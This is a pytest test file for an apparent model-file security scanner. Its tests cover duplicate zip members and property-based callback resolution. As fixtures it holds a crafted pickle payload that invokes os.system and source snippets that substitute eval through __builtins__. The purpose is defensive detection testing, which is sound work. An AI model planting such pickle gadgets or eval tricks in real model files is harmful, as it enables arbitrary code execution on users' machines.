def test_duplicate_zip_members_retain_direct_and_nested_budget_globals(tmp_path: Path) -> None:
    path = tmp_path / "duplicate.zip"
    payload = b"\x80\x04N0N0cos\nsystem\n)R."
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("model.pkl", payload)
        with pytest.warns(UserWarning, match="Duplicate name"):
            archive.writestr("model.pkl", pickle.dumps(payload.hex(), protocol=4))

    result = core.scan_model_directory_or_file(str(path), max_opcodes=5, cache_enabled=False)
    hits = [i for i in result.issues if i.details.get("pickle_rule_code") == "POST_BUDGET_GLOBAL"]
    assert {i.rule_code for i in hits} == {"S101", "S206"}


def test_uncertain_property_requires_a_possible_callback_source() -> None:
    source = (
        "q=[len]\nclass Box:\n @property\n def child(self):return q\n"
        "class Other:child=[len]\nclass Combined(Other,Box):pass\n"
        "b=Combined();b.child[0]=len\nanswer=q[0]('1+1')"
    )
    _assert_package_calls(source, set())
    for replacement, peers in (("len", True), ("eval", False), ("__builtins__['eval']", False)):
        calls, limits = _package_calls(source.replace("q=[len]", f"q=[{replacement}]"), peers=peers)
        assert calls or "jit_unresolved_property" in limits
